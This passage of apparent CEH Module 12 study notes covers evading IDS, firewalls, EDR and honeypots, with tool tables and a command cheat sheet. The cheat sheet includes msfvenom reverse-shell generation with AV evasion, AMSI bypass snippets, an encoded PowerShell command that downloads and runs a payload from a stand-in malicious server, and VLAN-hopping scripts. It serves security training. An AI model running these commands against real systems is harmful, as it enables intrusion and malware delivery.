| Timing-based Evasion | Sandbox evasion; execute at specific time/after victim actions; sleep patching, delay APIs, time bombs |
| Signed Binary Proxy Execution | Use trusted signed utilities (rundll32) to execute malicious code |
| Shellcode Encryption | XOR/RC4/AES encrypt shellcode; embed decryption keys; decrypt and execute in memory |
| Reducing Entropy | Incorporate low-entropy resources (images, chrome.dll strings) to appear less suspicious |
| Escaping the (local) AV Sandbox | Delay shellcode execution (calculate large prime numbers) to exceed sandbox analysis time |
| Disabling ETW | Patch EtwEventWrite function in ntdll.dll (replace initial instructions with return 0) |
| Direct System Calls / Evading "Mark of the Syscall" | Call NtAllocateVirtualMemory instead of VirtualAlloc; retrieve syscall ID from ntdll.dll, push arguments, call syscall [id] |
| Spoofing Thread Call Stack | Overwrite return address with 0x0 during Sleep() hook; restore after Sleep() returns |
| In-memory Encryption of Beacon | XOR encrypt shellcode memory during sleep; decrypt on Sleep() return |

---

## 8. IDS/FIREWALL EVADING TOOLS

| Tool | Source | Description |
|------|--------|-------------|
| **Traffic IQ Professional** | https://www.idappcom.com | Audits/validates security device behavior by generating standard/attack traffic between VMs; used to assess/test firewalls, IDS, IPS, routers, switches; generates custom attack traffic to bypass perimeter devices |
| **Nmap** | https://nmap.org | Network scanning; firewalk script |
| **Metasploit** | https://www.metasploit.com | Exploitation framework; templates for AV evasion |
| **PingRAT** | https://github.com | IDS/firewall evasion tool |
| **KoviD** | https://github.com | IDS/firewall evasion tool |
| **Green Tunnel** | https://github.com | IDS/firewall evasion tool |
| **Hyperion** | https://nullsecurity.net | IDS/firewall evasion tool |

**Packet Fragment Generator Tools:**
| Tool | Source | Description |
|------|--------|-------------|
| **Colasoft Packet Builder** | https://www.colasoft.com | Creates custom network packets and fragments them; creates Ethernet/ARP/IP/TCP/UDP packets; fragments so firewalls can't detect |
| NetScanTools Pro | https://www.netscantools.com | Packet generator |
| CommView | https://www.tamos.com | Packet generator |
| Ostinato | https://ostinato.org | Packet generator |
| WAN Killer | https://www.solarwinds.com | Packet generator |
| WireEdit | https://omnipacket.com | Packet generator |

---

## 9. HONEYPOT CONCEPTS

### 9.1 Honeypot
A honeypot = computer system on Internet intended to attract and trap unauthorized/illicit utilization attempts. Fake proxy run to frame attackers by logging traffic and sending complaints to victims' ISPs. No authorized activity/production value; any traffic to it likely probe/attack/compromise. Interaction with honeypot = likely malicious. Unique; flexible tool with many security applications. Helps prevent attacks, detect attacks, information gathering/research. Can log port access attempts or monitor attacker keystrokes (early warnings). Requires considerable maintenance effort.

### 9.2 Types of Honeypots (by Design Criteria)

| Type | Description | Examples |
|------|-------------|----------|
| **Low-interaction** | Emulate limited number of services/applications. If attacker does unexpected action, honeypot generates error. Captures limited info (transactional data, limited interactions). Cannot be completely compromised. Collects higher-level info about attack vectors (network probes, worm activity). | tiny-ssh-honeypot, KFSensor, Honeytrap |
| **Medium-interaction** | Simulate real OS + applications/services. Greater OS misconception than low-interaction. Log/analyze more complex attacks. Capture more useful data. Respond only to preconfigured commands (risk of intrusion increases). Attacker quickly discovers abnormal behavior. | Cowrie, Honeygrove, Kippo |
| **High-interaction** | No emulation; run actual vulnerable services/software on production systems with real OS/applications. Simulate all services/applications. Can be completely compromised (full access in controlled area). Capture complete attack vector info (techniques, tools, intent). More prone to infection. | Honeynet |
| **Pure** | Emulate real production network of target organization. Attackers devote time/resources to attacking critical production system. Uncover vulnerabilities; trigger alerts; early warnings; reduce intrusion risk. | — |

**KFSensor:** Low-interaction honeypot; implements vulnerable system services and Trojans; monitors all TCP/UDP/ICMP ports and services; identifies/raises alerts on port scanning and DoS attacks.

**Honeytrap:** Low-interaction honeypot; observes attacks against TCP/UDP services. Runs as daemon; starts server processes dynamically on requested ports. Attackers tricked into sending responses. Received data concatenated into string stored in database ("attack string"). Parses attack strings for download commands; if detected, accesses corresponding file. Supports FTP, TFTP. Identifies/logs HTTP_URIs.

**Cowrie:** Medium-to-high interaction SSH/Telnet honeypot; logs brute-force and shell interactions. Medium mode emulates UNIX via Python; high mode functions as SSH/Telnet proxy observing attacker behavior on another system.

**Honeynet:** High-interaction honeypot example; architecture (entire network of computers designed to be attacked). Real computers running real applications; all activities monitored/logged. "Bad guys" find/attack/break in without knowing it's a honeynet. Activities captured via kernel modules inserted into systems. Honeywall gateway controls attacker activity (allows inbound traffic to victims, controls outbound via IPS).

### 9.3 Types of Honeypots (by Deployment Strategy)

| Type | Description |
|------|-------------|
| **Production Honeypots** | Deployed inside production network with other production servers. Improve security; capture limited info about adversaries. Low-interaction category. Used by large organizations. Help find internal flaws/attackers. |
| **Research Honeypots** | High-interaction; deployed by research institutes, governments, military. Gain detailed knowledge about intruder actions. In-depth info about attack performance, vulnerability exploitation, techniques/methods. Improve prevention/detection/security mechanisms. Don't contribute to direct company security. |

### 9.4 Types of Honeypots (by Deception Technology)

| Type | Description |
|------|-------------|
| **Malware Honeypots** | Trap malware campaigns/attempts. Simulated with known vulnerabilities (outdated APIs, vulnerable SMBv1); emulate Trojans, viruses, backdoors. Lure attackers into exploitation; identify attack patterns, malware signatures, threat actors. |
| **Database Honeypots** | Fake databases vulnerable to SQL injection, database enumeration. Trick attackers into thinking they contain sensitive info (credit cards, employee DBs). All info fake/simulated. Identify attack patterns, TTPs for database attacks. |
| **Spam Honeypots** | Target spammers abusing open mail relays/proxies. Mail servers accepting emails from any source. Info about spammers and activities. |
| **Email Honeypots** | Fake email addresses attracting fake/malicious emails. Distributed across open Internet/dark web. Monitor incoming emails; identify deception techniques; warn employees. |
| **Spider Honeypots** | Trap web crawlers/spiders extracting info (URLs, contact details, directory details). Fake website emulated as legitimate. Crawlers identified and blacklisted. |
| **Honeynets** | Networks of honeypots. Determine entire adversary capabilities. Deployed in isolated virtual environment with vulnerable servers. Record TTPs used to enumerate/exploit networks. |

### 9.5 Honeypot Tools

| Tool | Source | Description |
|------|--------|-------------|
| **HoneyBOT** | https://www.atomicsoftwaresolutions.com | Medium-interaction honeypot for Windows. Safe environment to capture/interact with unsolicited traffic. Easy-to-use for network security research or early-warning IDS. |
| Blumira honeypot software | https://www.blumira.com | Honeypot tool |
| NeroSwarm Honeypot | https://neroswarm.com | Honeypot tool |
| Valhala Honeypot | https://sourceforge.net | Honeypot tool |
| Cowrie | https://github.com | Honeypot tool |
| StingBox | https://www.stingbox.com | Honeypot tool |

---

## 10. DETECTING HONEYPOTS

Detecting honeypots = crucial for attackers to avoid traps. Techniques: service fingerprinting, response time analysis, unexpected open ports, weak system configurations.

| Method | Description | Example Command |
|--------|-------------|-----------------|
| **Fingerprinting the Running Service** | Identify specific services on network device. Honeypots emulate services but may not perfectly replicate real service → discrepancies. Use Nmap. | `nmap -sV -p 80 [target_ip]` |
| **Analyzing Response Time** | Honeypots exhibit slower/inconsistent response times (additional logging/monitoring layers). Measure latency; compare with expected norms. Use Ping, Traceroute, Nmap. | `nmap -p 80 --scan-delay 1s --max-retries 5 target_ip` |
| **Analyzing MAC Address** | MAC prefix = OUI (manufacturer ID). Examine irregularities → identify virtualization/honeypot software. | `arp-scan --interface=eth0 --localnet` |
| **Enumerating Unexpected Open Ports** | Honeypots have open ports not typical in regular systems or higher number than normal servers. Red flag. | `nmap -p- [target_ip]` |
| **Analyzing System Configuration and Metadata** | Scrutinize configuration settings, system metadata, environmental info. Examine banners (SSH welcome, HTTP headers) and metadata for OS, versions, config details. | — |

**Indicators:** Discrepancies between claimed and actual service behavior; consistently high/variable response times; unusual OUI MAC addresses; additional open ports beyond standard (80/443); default configurations, outdated banners, discrepancies in system info.

### 10.1 Detecting and Defeating Honeypots

| Technique | Description |
|-----------|-------------|
| **Layer 7 Tar Pits** | Respond slowly to incoming SMTP commands. Identify by latency of response from service. |
| **Layer 4 Tar Pits** | Manipulate TCP/IP stack; iptables accept connection then switch to zero-window size (block attacker; no data transferred; cannot be terminated). Labrea example. Identify by TCP window size (continuously acknowledges while window = 0). |
| **Layer 2 Tar Pits** | Block network penetration. Detect via responses with unique MAC address 0:0:f:ff:ff:ff (black hole). Analyze ARP responses. |
| **VMware Honeypots** | Identify VMware VMs by analyzing MAC address (IEEE standards for VMware Inc. MAC range). |
| **Honeyd Honeypot** | Network-simulated/service-simulated deployment engine; responds to SMTP with fake responses. Identify via time-based TCP fingerprinting (SYN proxy behavior). |
| **UML Honeypot** | User-Mode Linux (open-source VM). Identify via /proc/mounts, /proc/interrupts, /proc/cmdline (UML-specific info). |
| **Snort_inline Honeypot** | Modified Snort IDS capable of packet manipulation; rewrites iptables rules; GenII honeynets. Identify by analyzing outgoing packets (dropped packets = black hole; modified packets capturable). |
| **Fake AP** | Fake 802.11b beacon frames with random ESSID/BSSID. Send beacons only, no fake traffic. Monitor network traffic to detect. |
| **Bait and Switch Honeypots** | Redirect malicious traffic to honeypot after intrusion detected. Identify via TCP/IP parameters (RTT, TTL, TCP timestamp). |

### 10.2 Honeypot Detection Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Send-Safe Honeypot Hunter** | http://www.send-safe.com | Checks lists of HTTPS/SOCKS proxies for "honeypots." Checks HTTPS, SOCKS4, SOCKS5 proxies with any ports; checks multiple proxylists; uploads valid proxies to FTP; processes proxylists automatically |
| SniffingBear | — | Honeypot detection tool |

---

## 11. QUICK REFERENCE CHEAT SHEET — KEY COMMANDS

### Firewalking / Port Scanning
```bash
nmap -sV -p 80 [target_ip]          # Service fingerprinting
nmap -p- [target_ip]                # Scan all 65535 ports
nmap -p 80 --scan-delay 1s --max-retries 5 [target_ip]  # Response time analysis
```

### Banner Grabbing
```bash
telnet mail.targetcompany.org 25    # SMTP banner grabbing
```

### MAC Address Analysis
```bash
arp-scan --interface=eth0 --localnet   # Enumerate MAC addresses
```

### Proxy Configuration (Windows)
- Control Panel → Network and Internet → Internet Options → Connections → LAN settings
- Use a proxy server: [IP] [Port (default 8080)]

### ICMP Tunneling
- Tool: ICMPTX (https://codeberg.org)
- Tunnel commands in ICMP Echo packet payload

### ACK Tunneling
- Tools: Hping, Nping
- Craft ACK packets with malicious payloads over existing session

### HTTP Tunneling
- Tools: Chisel, HTTPort, HTTHost, Tunna
- Tunnel via TCP port 80

### HTTPort + HTTHost Steps
1. Disable IIS Admin + WWW Publishing Service
2. Run HTTHost (default settings, port 90)
3. Configure HTTPort: Proxy = HTTHost IP:90, password
4. Port Mapping: add mapping for target
5. Start HTTPort; `ftp 127.0.0.1`

### SSH Tunneling
```bash
ssh –f user@server –L 5000:server:25 –N
```
- Bitvise: Local/Remote/Dynamic port forwarding (SOCKS at localhost:1080)

### DNS Tunneling
- Tools: iodine (iodined server + iodine client), dnscat2
- Tunnel IPv4 through DNS port 53

### VLAN Hopping (VLANPWN)
```bash
python3 DoubleTagging.py --interface eth0 --nativevlan 1 --targetvlan 20 --victim [IP] --attacker [IP]
python3 DTPHijacking.py --interface eth0
```

### NAC Bypass (Pre-authenticated Device)
- Tool: nac_bypass_setup.sh (Raspberry Pi + 2 network adapters)
- Additional: FENRIR, NACkered, Silentbridge, BITM

### Ghostwriting
```bash
cd /opt/ghostwriting/
sudo ./ghostwriting.sh
```

### DLL Hijacking (AppLocker/Whitelisting bypass)
```
regsvr32.exe /s /n /u /i:"C:\path_to_malicious.dll"
```

### Dechaining Macros (VBScript examples)
- ShellCOM: `GetObject("new:C08AFD90-...").Document.Application.ShellExecute "calc.exe",...`
- WMI: `objProcess.Create("calc.exe", Null, objConfig, intProcessID)`
- Scheduled tasks, registry Run key, file dropping, XMLHTTP download
- Metasploit VBA: `msfvenom -p generic/custom PAYLOADFILE=calc.exe -a x64 --platform windows -f vba-exe`

### Process Injection APIs
- VirtualAllocEx(), WriteProcessMemory(), CreateRemoteThread()

### LoLBins (EDR bypass)
```
C:\> ConfigSecurityPolicy.exe [http://example.com/payload]
C:\> CustomShellHost.exe
```

### Metasploit Template AV Evasion
```bash
msfvenom -p windows/shell_reverse_tcp lhost=[IP] lport=444 -f exe > Windows.exe
# Edit template.c: #define SCSIZE 4000
i686-w64-mingw32-gcc template.c -lws2_32 -o evasion.exe
msfvenom -p windows/shell_reverse_tcp lhost=[IP] lport=444 -x evasion.exe -f exe > bypass.exe
```

### AMSI Bypass
```powershell
powershell -version 2                          # Downgrade
"Inv"+"o"+"ke"+"-Mimi"+"katz"                  # Obfuscation
$mem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal(9076)  # Force error
[System.Reflection.Assembly]::LoadFile("ASBBypass.dll"); [Amsi]::Bypass()  # Memory hijack
```

### Encoded Commands
```powershell
$command = "Invoke-WebRequest -Uri http://malicious.server/payload.exe -OutFile C:\Users\Public\payload.exe; Start-Process C:\Users\Public\payload.exe"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($command)
$encodedCommand = [Convert]::ToBase64String($bytes)
```

### Packet Fragment Generation
- Tools: Colasoft Packet Builder, NetScanTools Pro, CommView, Ostinato, WAN Killer, WireEdit

---

## 12. COMPLETE EVASION METHODOLOGY SUMMARY

| Phase | Technique | Tools | Key Steps/Commands |
|-------|-----------|-------|-------------------|
| **Recon** | Port scanning, banner grabbing, firewalking | Nmap, telnet, Firewalk | Identify open ports, service versions, firewall ACLs, firmware version |
| **IDS Evasion** | Insertion, evasion, fragmentation, TTL, session splicing, Unicode, polymorphic/ASCII shellcode, DoS, obfuscation, false positives | Nessus, Colasoft Packet Builder, custom scripts | Fragment packets, manipulate TTL, splice sessions, encode shellcode, flood IDS resources |
| **Firewall Evasion** | IP spoofing, source routing, tiny fragments, proxy, ICMP/ACK/HTTP/SSH/DNS tunneling, HTML smuggling, BITS, Windows BITS | Hping, Nping, ICMPTX, Chisel, HTTPort/HTTHost, OpenSSH/Bitvise, iodine/dnscat2, bitsadmin | Spoof source IP, route via source routing, tunnel through allowed ports/protocols |
| **NAC Evasion** | VLAN hopping, pre-authenticated device | VLANPWN, nac_bypass_setup.sh, FENRIR, NACkered | DTP trunking (dynamic auto/desirable), Raspberry Pi between device and auth server |
| **Endpoint/EDR Evasion** | Ghostwriting, DLL hijacking, dechaining macros, memory hook clearing, process injection, LoLBins, CPL sideloading, ChatGPT, Metasploit templates, AMSI bypass | x64dbg, Ghostwriting.sh, msfvenom, bitsadmin, CustomShellHost.exe, ConfigSecurityPolicy.exe | Unhook EDR DLLs, inject into processes, use signed binaries, encoded commands, direct syscalls |
| **Honeypot Detection** | Service fingerprinting, response time, MAC analysis, port enumeration, config analysis | Nmap, arp-scan, Send-Safe Honeypot Hunter, SniffingBear | `nmap -sV`, `arp-scan`, detect tar pits, VMware/Honeyd/UML/Snort_inline honeypots |

---

*End of Cheat Sheet — CEH Module 12: Evading IDS, Firewalls, and Honeypots*
